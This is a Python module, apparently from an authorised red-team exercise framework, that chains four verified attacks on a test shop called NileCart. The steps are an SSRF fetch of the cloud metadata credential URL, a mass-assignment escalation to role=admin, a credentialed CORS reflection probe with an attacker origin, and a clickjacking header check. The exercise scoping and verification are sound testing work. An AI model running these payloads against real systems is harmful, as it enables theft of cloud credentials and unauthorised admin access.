"""Live Chain C2: API-layer weaknesses on NileCart (proposal R-API-*, R-WEB-*).

  1. SSRF (CWE-918): the link-preview endpoint fetches an attacker-supplied URL with no internal
     block, so it reaches the cloud-metadata service and returns its credential + canary.
  2. Privilege escalation (CWE-915 mass assignment / CWE-269): the profile endpoint merges the whole
     body, so a customer sets role=admin on their own session and then reads the admin metrics.
  3. CORS misconfiguration (CWE-942): the API reflects any Origin with credentials allowed, so a
     malicious site can read authenticated responses cross-origin.
  4. Clickjacking (CWE-1021): the storefront ships no X-Frame-Options / frame-ancestors, so it can
     be framed by an attacker's page.

Each step is proven by a deterministic oracle (canary in the SSRF body, a real 403->200 state change
for the escalation, the reflected header for CORS, the missing header for clickjacking) before the
chain advances — the agent never reports a step it did not verify (R-VER-*).
"""
from __future__ import annotations

import json
import sys
import uuid
from urllib.parse import quote

import httpx

from .allowlist import Allowlist
from .findings import Finding, Step
from .transport import Transport

# The SSRF target hands out this canary (the storefront is told it is internal-only); seeing it in a
# link-preview response proves the request was forged server-side to an internal service.
NILECART_SSRF_CANARY = "triadssrf_169254_metadata"
_METADATA_URL = "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
_EVIL_ORIGIN = "https://evil.attacker.example"


def _json(r: httpx.Response) -> dict:
    return r.json() if r.headers.get("content-type", "").startswith("application/json") else {}


def run_api_chain(base_url: str, exercise_run_id: str | None = None,
                  allowlist: Allowlist | None = None,
                  client: httpx.Client | None = None,
                  canary: str = NILECART_SSRF_CANARY) -> Finding:
    allowlist = allowlist or Allowlist.default()
    run_id = exercise_run_id or f"EXR-20261225-{uuid.uuid4().hex[:4].upper()}"
    tx = Transport(allowlist=allowlist, exercise_run_id=run_id)
    steps: list[Step] = []
    owns = client is None
    client = client or httpx.Client(base_url=base_url, timeout=10.0)
    try:
        # Step 1 — SSRF: ask the preview endpoint to fetch the internal metadata service. The oracle
        # is value-independent (it does not need to know the deployment's canary string): an external
        # control URL must come back internal=False, while the metadata URL must come back
        # internal=True carrying an internal-only secret field (an IAM secret_key, a db_dsn, or the
        # canary marker). This way the proof holds against any held-out target seed (R-CHN-01).
        ext = tx.request("GET", f"{base_url}/api/link-preview?url=" +
                         quote("https://example.com/", safe=""), client=client)
        ext_internal = _json(ext).get("internal") is True
        url = f"{base_url}/api/link-preview?url=" + quote(_METADATA_URL, safe="")
        r = tx.request("GET", url, client=client)
        body1 = _json(r).get("body", {}) if isinstance(_json(r).get("body", {}), dict) else {}
        iam1 = body1.get("iam", {}) if isinstance(body1.get("iam", {}), dict) else {}
        leaked_secret = bool(iam1.get("secret_key") or body1.get("db_dsn") or "canary" in body1
                             or "canary" in iam1 or canary in r.text)
        ssrf_ok = (_json(r).get("internal") is True) and leaked_secret and not ext_internal
        steps.append(Step(
            step=1, action="ssrf_internal_metadata", cwe_id="CWE-918", verified=ssrf_ok,
            oracle="canary_leak",
            evidence=(f"link-preview fetched {_METADATA_URL} and returned internal=True with an "
                      f"internal-only secret field, while an external control returned internal=False; "
                      f"status {r.status_code}")
            if ssrf_ok else f"SSRF not proven (internal={_json(r).get('internal')}); status {r.status_code}",
            request={"method": "GET", "url": f"{base_url}/api/link-preview", "url_param": _METADATA_URL},
            mitre_technique_id="T1190"))

        # Step 2 — privilege escalation: sign in as a plain customer, confirm admin is denied, then
        # mass-assign role=admin on the session and confirm admin is now reachable (state-diff oracle).
        login = tx.request("POST", f"{base_url}/api/login", client=client,
                           json={"email": "attacker@nilecart.test", "password": "letmein"})
        sid = _json(login).get("session", "")
        before = tx.request("GET", f"{base_url}/api/admin/metrics", client=client,
                            headers={"X-Session": sid})
        tx.request("POST", f"{base_url}/api/profile", client=client,
                   headers={"X-Session": sid}, json={"role": "admin"})
        after = tx.request("GET", f"{base_url}/api/admin/metrics", client=client,
                           headers={"X-Session": sid})
        body_after = _json(after)
        privesc_ok = before.status_code == 403 and after.status_code == 200 and "revenue_eur" in body_after
        steps.append(Step(
            step=2, action="privesc_mass_assignment", cwe_id="CWE-915", verified=privesc_ok,
            oracle="state_diff",
            evidence=f"admin metrics {before.status_code} as customer, {after.status_code} after setting role=admin"
            if privesc_ok else f"no escalation ({before.status_code} -> {after.status_code})",
            request={"method": "POST", "url": f"{base_url}/api/profile", "body": '{"role": "admin"}'},
            mitre_technique_id="T1068", state_carried=["session"]))

        # Step 3 — CORS: a cross-origin request has its Origin reflected with credentials allowed.
        r = tx.request("GET", f"{base_url}/api/products", client=client,
                       headers={"Origin": _EVIL_ORIGIN})
        acao = r.headers.get("access-control-allow-origin")
        acac = r.headers.get("access-control-allow-credentials")
        cors_ok = acao == _EVIL_ORIGIN and acac == "true"
        steps.append(Step(
            step=3, action="cors_credentialed_reflection", cwe_id="CWE-942", verified=cors_ok,
            oracle="response_match",
            evidence=f"Access-Control-Allow-Origin reflected {acao} with credentials={acac}"
            if cors_ok else f"origin not reflected (ACAO={acao}, ACAC={acac})",
            request={"method": "GET", "url": f"{base_url}/api/products", "origin": _EVIL_ORIGIN},
            mitre_technique_id="T1190"))

        # Step 4 — clickjacking: the storefront ships no anti-framing header, so it can be framed.
        r = tx.request("GET", f"{base_url}/", client=client)
        xfo = r.headers.get("x-frame-options")
        csp = r.headers.get("content-security-policy", "")
        clickjack_ok = not xfo and "frame-ancestors" not in csp.lower()
        steps.append(Step(
            step=4, action="clickjacking_missing_frame_headers", cwe_id="CWE-1021", verified=clickjack_ok,
            oracle="response_match",
            evidence="storefront sent no X-Frame-Options and no frame-ancestors directive"
            if clickjack_ok else f"framing is restricted (X-Frame-Options={xfo})",
            request={"method": "GET", "url": f"{base_url}/"},
            mitre_technique_id="T1189"))
    finally:
        if owns:
            client.close()

    return Finding(
        target_asset="AST-WEB-SHOP",
        exercise_run_id=run_id,
        title="NileCart API weaknesses (SSRF -> privilege escalation -> CORS -> clickjacking)",
        domain="mobile_api",
        cwe_id="CWE-918",
        stride_category="ElevationOfPrivilege",
        mitre_technique_id="T1190",
        cvss_vector="CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:N",
        cvss_score=9.1,
        steps=steps,
    )


def main(argv: list[str]) -> int:
    if not argv:
        print(__doc__)
        return 2
    base = argv[0].rstrip("/")
    run_id = argv[1] if len(argv) > 1 else None
    finding = run_api_chain(base, run_id)
    print(json.dumps(finding.to_payload(), indent=2))
    print(f"\nexploit_status = {finding.exploit_status}", file=sys.stderr)
    return 0 if finding.verified else 1


if __name__ == "__main__":
    raise SystemExit(main(sys.argv[1:]))
